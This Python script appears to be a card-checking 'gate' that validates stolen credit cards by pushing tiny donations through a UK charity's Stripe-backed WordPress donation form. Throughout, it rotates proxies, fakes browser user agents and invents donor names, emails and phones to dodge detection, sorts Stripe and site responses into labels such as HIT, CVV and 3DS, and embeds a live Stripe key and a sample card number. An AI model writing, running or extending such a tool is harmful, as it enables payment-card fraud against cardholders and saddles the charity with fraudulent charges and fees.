# agate.py - River Network Charity Stripe Gateway
# Full Proxy Support (All Formats) - Async Version
import requests
import json
import time
import random
import uuid
import asyncio
import os
from faker import Faker

fake = Faker("en_US")

# ========== PROXY SUPPORT (ALL FORMATS) ==========
_proxy_pool = []
_proxy_last_loaded = 0

def parse_proxy(proxy_str: str):
    """
    Parse proxy string in various formats:
    - ip:port
    - user:pass@ip:port
    - protocol://ip:port
    - protocol://user:pass@ip:port
    - socks4://ip:port
    - socks5://ip:port
    """
    proxy_str = proxy_str.strip()
    if not proxy_str:
        return None
    
    if '://' in proxy_str:
        protocol, rest = proxy_str.split('://', 1)
    else:
        protocol = 'http'
        rest = proxy_str
    
    if '@' in rest:
        auth, address = rest.split('@', 1)
        if ':' in auth:
            user, password = auth.split(':', 1)
        else:
            user, password = auth, ''
    else:
        user, password = '', ''
        address = rest
    
    if ':' in address:
        ip, port = address.split(':', 1)
    else:
        ip, port = address, '8080'
    
    proxy_url = f"{protocol}://"
    if user and password:
        proxy_url += f"{user}:{password}@"
    proxy_url += f"{ip}:{port}"
    
    return {
        "http": proxy_url,
        "https": proxy_url
    }

def load_proxies():
    global _proxy_pool, _proxy_last_loaded
    _proxy_pool = []
    
    try:
        if os.path.exists("proxies.txt"):
            with open("proxies.txt", "r", encoding="utf-8") as f:
                for line in f:
                    line = line.strip()
                    if line and not line.startswith("#"):
                        parsed = parse_proxy(line)
                        if parsed:
                            _proxy_pool.append(parsed)
            
            if _proxy_pool:
                _proxy_last_loaded = time.time()
                print(f"✅ Loaded {len(_proxy_pool)} proxies")
                return True
    except Exception as e:
        print(f"⚠️ Proxy load error: {e}")
    return False

def get_random_proxy():
    global _proxy_pool
    if not _proxy_pool:
        load_proxies()
    if _proxy_pool:
        return random.choice(_proxy_pool)
    return None

def reload_proxies():
    global _proxy_pool
    _proxy_pool = []
    return load_proxies()

# ========== CLASSIFICATION KEYS ==========
success_keys = ["thank", "Thanks", "redirectUrl", "succeeded", "confirmation", "Successful!", "Successful", "hide_form", "Success!", "donation", "complete", "Payment successful", "appreciate"]
ccn_keys = ["security code is incorrect", "INCORRECT_CVV", "card number is incorrect", "invalid", "Your card number is incorrect"]
declined_keys = ["cannot be processed", "CARD_DECLINED", "Your card was declined.", "generic_decline", "declined"]
cvv_keys = ["transaction_not_allowed", "Your card does not support this type of purchase", "do_not_honor", "CVC"]
insufficient_keys = ["insufficient", "INSUFFICIENT_FUNDS", "Insufficient Funds", "low funds"]
expired_keys = ["card has expired"]
otp_keys = ["Verifying", "action_required", "verifying", "call_next_method", "requires_source_action", "requires_action", "3d_secure", "authenticate"]

def classify_response(last):
    if not last:
        return "DEAD"
    last_lower = str(last).lower()
    if any(key.lower() in last_lower for key in success_keys):
        return "HIT"
    if any(key.lower() in last_lower for key in otp_keys):
        return "3DS"
    if any(key.lower() in last_lower for key in ccn_keys):
        return "CCN"
    if any(key.lower() in last_lower for key in cvv_keys):
        return "CVV"
    if any(key.lower() in last_lower for key in insufficient_keys):
        return "INSUFFICIENT"
    if any(key.lower() in last_lower for key in expired_keys):
        return "EXPIRED"
    if any(key.lower() in last_lower for key in declined_keys):
        return "DECLINED"
    return "DEAD"

def gen_random_user_agent():
    chrome_version = random.randint(120, 137)
    agents = [
        f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{chrome_version}.0.0.0 Safari/537.36",
        f"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{chrome_version}.0.0.0 Mobile Safari/537.36",
        f"Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.0 Mobile/15E148 Safari/604.1",
    ]
    return random.choice(agents)

def gen_random_name():
    return fake.first_name(), fake.last_name()

def gen_random_email(first_name, last_name):
    domains = ["@gmail.com", "@hotmail.com", "@outlook.com", "@yahoo.com"]
    return f"{first_name.lower()}{random.randint(1000, 99999)}{random.choice(domains)}"

def gen_random_guid():
    return f"{uuid.uuid4()}{random.randint(10000, 99999)}"

def gen_random_phone():
    return f"07{random.randint(10000000, 99999999)}"

def gen_random_amount():
    cents = random.randint(50, 150)
    return f"{cents // 100}.{cents % 100:02d}"

# ========== MAIN TELE FUNCTION ==========
async def Tele(ccx: str, gate: str = "ch1", proxies: dict = None):
    """
    Check credit card - River Network Charity Gateway
    
    Args:
        ccx: Credit card string in format "cc|mm|yy|cvc"
        gate: Gateway name (unused, kept for compatibility)
        proxies: Optional proxy dict (auto-load if not provided)
    
    Returns:
        tuple: (response_message, amount, gate_name)
    """
    # Auto-load proxy if not provided
    if proxies is None:
        proxies = get_random_proxy()
    
    # Rate limit protection
    await asyncio.sleep(random.uniform(0.3, 1.0))
    
    gate_name = "rivernetwork"
    charge_amount = gen_random_amount()
    
    # Parse card
    ccx = ccx.strip()
    parts = ccx.split("|")
    if len(parts) != 4:
        return f"ERROR: Invalid format", charge_amount, gate_name

    n, mm, yy, cvc = parts
    if len(yy) == 4 and yy.startswith("20"):
        yy = yy[2:4]

    # Generate fake info
    first_name, last_name = gen_random_name()
    full_name = f"{first_name} {last_name}"
    email = gen_random_email(first_name, last_name)
    phone = gen_random_phone()

    # Generate GUIDs for Stripe
    guid = gen_random_guid()
    muid = gen_random_guid()
    sid = gen_random_guid()
    client_session_id = gen_random_guid()
    wallet_config_id = str(uuid.uuid4())

    # Stripe Key (from curl)
    stripe_key = "pk_live_51Op8d8GLdQ7N2bVjuMWV6qteyKXoHklyfJXorljrH32nZ9vLEJyvfN77EY4Clpdlkd1AN7xjrd17nJWolSI4bpNA004zu0cPZh"

    session = requests.Session()
    
    # Apply proxy
    if proxies:
        session.proxies.update(proxies)
        proxy_display = proxies.get('http', 'N/A')
        if '@' in proxy_display:
            parts_proxy = proxy_display.split('@')
            if len(parts_proxy) == 2:
                auth_part = parts_proxy[0].split('://')
                if len(auth_part) == 2:
                    proxy_display = f"{auth_part[0]}://***@{parts_proxy[1]}"
        print(f"🔑 Using proxy: {proxy_display}")
        
    session.cookies.set('__stripe_mid', muid)
    session.cookies.set('__stripe_sid', sid)

    # ===== STEP 1: Create Payment Method with Stripe =====
    url_stripe = "https://api.stripe.com/v1/payment_methods"
    stripe_data = (
        f'type=card'
        f'&billing_details[name]={full_name}'
        f'&card[number]={n}'
        f'&card[cvc]={cvc}'
        f'&card[exp_month]={mm}'
        f'&card[exp_year]={yy}'
        f'&guid={guid}'
        f'&muid={muid}'
        f'&sid={sid}'
        f'&pasted_fields=number'
        f'&payment_user_agent=stripe.js%2F5f12795ce5%3B+stripe-js-v3%2F5f12795ce5%3B+card-element'
        f'&referrer=https%3A%2F%2Frivernetworkcharity.org.uk'
        f'&time_on_page={random.randint(10000, 90000)}'
        f'&client_attribution_metadata[client_session_id]={client_session_id}'
        f'&client_attribution_metadata[merchant_integration_source]=elements'
        f'&client_attribution_metadata[merchant_integration_subtype]=card-element'
        f'&client_attribution_metadata[merchant_integration_version]=2017'
        f'&client_attribution_metadata[wallet_config_id]={wallet_config_id}'
        f'&key={stripe_key}'
    )
    
    headers_stripe = {
        'authority': 'api.stripe.com',
        'accept': 'application/json',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://js.stripe.com',
        'referer': 'https://js.stripe.com/',
        'user-agent': gen_random_user_agent(),
        'accept-language': 'en-US,en;q=0.9',
        'cache-control': 'no-cache',
        'pragma': 'no-cache',
        'sec-ch-ua': '"Not A(Brand";v="8", "Chromium";v="132"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-site',
    }

    try:
        resp = session.post(url_stripe, headers=headers_stripe, data=stripe_data, timeout=30)
    except requests.exceptions.ProxyError as e:
        return f"PROXY_ERROR: {str(e)[:50]}", charge_amount, gate_name
    except Exception as e:
        return f"NETWORK_ERROR: {str(e)[:50]}", charge_amount, gate_name

    # Parse Stripe response
    if resp.status_code != 200:
        try:
            err = resp.json().get('error', {})
            err_msg = err.get('message', resp.text[:200])
        except:
            err_msg = resp.text[:200]
        
        err_lower = str(err_msg).lower()
        if 'number' in err_lower and ('incorrect' in err_lower or 'invalid' in err_lower):
            return "Your card number is incorrect", charge_amount, gate_name
        if 'cvc' in err_lower or 'cvv' in err_lower:
            return "security code is incorrect", charge_amount, gate_name
        if 'expired' in err_lower:
            return "card has expired", charge_amount, gate_name
        if 'insufficient' in err_lower:
            return "insufficient funds", charge_amount, gate_name
        if 'declined' in err_lower:
            return "Your card was declined.", charge_amount, gate_name
        if '3d' in err_lower or 'authentication' in err_lower:
            return "3D Secure authentication required", charge_amount, gate_name
        return f"STRIPE_ERROR: {err_msg[:80]}", charge_amount, gate_name

    try:
        resp_json = resp.json()
        if 'id' not in resp_json:
            return "STRIPE_ERROR: No payment method", charge_amount, gate_name
        payment_method_id = resp_json['id']
    except:
        return "JSON_PARSE_ERROR", charge_amount, gate_name

    # ===== STEP 2: Submit Donation Form =====
    url_wp = "https://rivernetworkcharity.org.uk/wp-admin/admin-ajax.php"
    
    wp_data = (
        f'action=wp_full_stripe_inline_donation_charge'
        f'&wpfs-form-name=RiverNetworkDonation'
        f'&wpfs-form-get-parameters=%257B%257D'
        f'&wpfs-custom-amount=other'
        f'&wpfs-custom-amount-unique={charge_amount}'
        f'&wpfs-donation-frequency=one-time'
        f'&wpfs-card-holder-email={email}'
        f'&wpfs-card-holder-name={full_name}'
        f'&wpfs-stripe-payment-method-id={payment_method_id}'
    )

    headers_wp = {
        'authority': 'rivernetworkcharity.org.uk',
        'accept': 'application/json, text/javascript, */*; q=0.01',
        'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'origin': 'https://rivernetworkcharity.org.uk',
        'referer': 'https://rivernetworkcharity.org.uk/giving/',
        'user-agent': gen_random_user_agent(),
        'x-requested-with': 'XMLHttpRequest',
        'accept-language': 'en-US,en;q=0.9',
        'cache-control': 'no-cache',
        'pragma': 'no-cache',
        'sec-ch-ua': '"Not A(Brand";v="8", "Chromium";v="132"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
    }

    # Add cookies from Stripe session
    session.cookies.set('__stripe_mid', muid)
    session.cookies.set('__stripe_sid', sid)

    try:
        r2 = session.post(url_wp, data=wp_data, headers=headers_wp, timeout=30)
    except requests.exceptions.ProxyError as e:
        return f"PROXY_ERROR: {str(e)[:50]}", charge_amount, gate_name
    except Exception as e:
        return f"NETWORK_ERROR: {str(e)[:50]}", charge_amount, gate_name

    # ===== Parse WordPress Response =====
    try:
        resp_json = r2.json()
        
        # Check for success
        if resp_json.get('success') == True:
            return "Thank you for your donation!", charge_amount, gate_name
        
        # Check for errors
        if 'data' in resp_json and 'errors' in resp_json['data']:
            errors = resp_json['data']['errors']
            error_text = " ".join([msg for msgs in errors.values() for msg in msgs])
            
            if "Too Many Requests" in error_text:
                return "RATE_LIMITED - Too Many Requests", charge_amount, gate_name
            
            status = classify_response(error_text)
            
            if status == "HIT":
                return "Thank you for your donation!", charge_amount, gate_name
            elif status == "CCN":
                return "security code is incorrect", charge_amount, gate_name
            elif status == "CVV":
                return "security code is incorrect", charge_amount, gate_name
            elif status == "3DS":
                return "3D Secure authentication required", charge_amount, gate_name
            elif status == "INSUFFICIENT":
                return "insufficient funds", charge_amount, gate_name
            elif status == "EXPIRED":
                return "card has expired", charge_amount, gate_name
            elif status == "DECLINED":
                return "Your card was declined.", charge_amount, gate_name
            else:
                return f"DEAD - {error_text[:80]}", charge_amount, gate_name
        
        # Check for message field
        message = resp_json.get('message', str(resp_json))
        
        if "Too Many Requests" in str(message):
            return "RATE_LIMITED - Too Many Requests", charge_amount, gate_name
        
        status = classify_response(message)
        if status == "HIT":
            return "Thank you for your donation!", charge_amount, gate_name
        elif status == "CCN":
            return "security code is incorrect", charge_amount, gate_name
        elif status == "INSUFFICIENT":
            return "insufficient funds", charge_amount, gate_name
        elif status == "3DS":
            return "3D Secure authentication required", charge_amount, gate_name
        elif status == "DECLINED":
            return "Your card was declined.", charge_amount, gate_name
        else:
            return f"DEAD - {message[:80]}", charge_amount, gate_name

    except json.JSONDecodeError:
        text = r2.text[:200]
        if "thank" in text.lower() or "success" in text.lower():
            return "Thank you for your donation!", charge_amount, gate_name
        else:
            return f"DEAD - {text[:80]}", charge_amount, gate_name


# ========== TEST ==========
if __name__ == "__main__":
    import asyncio
    
    # Load proxies first
    print("Loading proxies...")
    load_proxies()
    
    # Test with a card
    test = "6011499486297185|11|26|398"
    print(f"\nTesting card: {test}")
    result = asyncio.run(Tele(test))
    print(f"Result: {result}")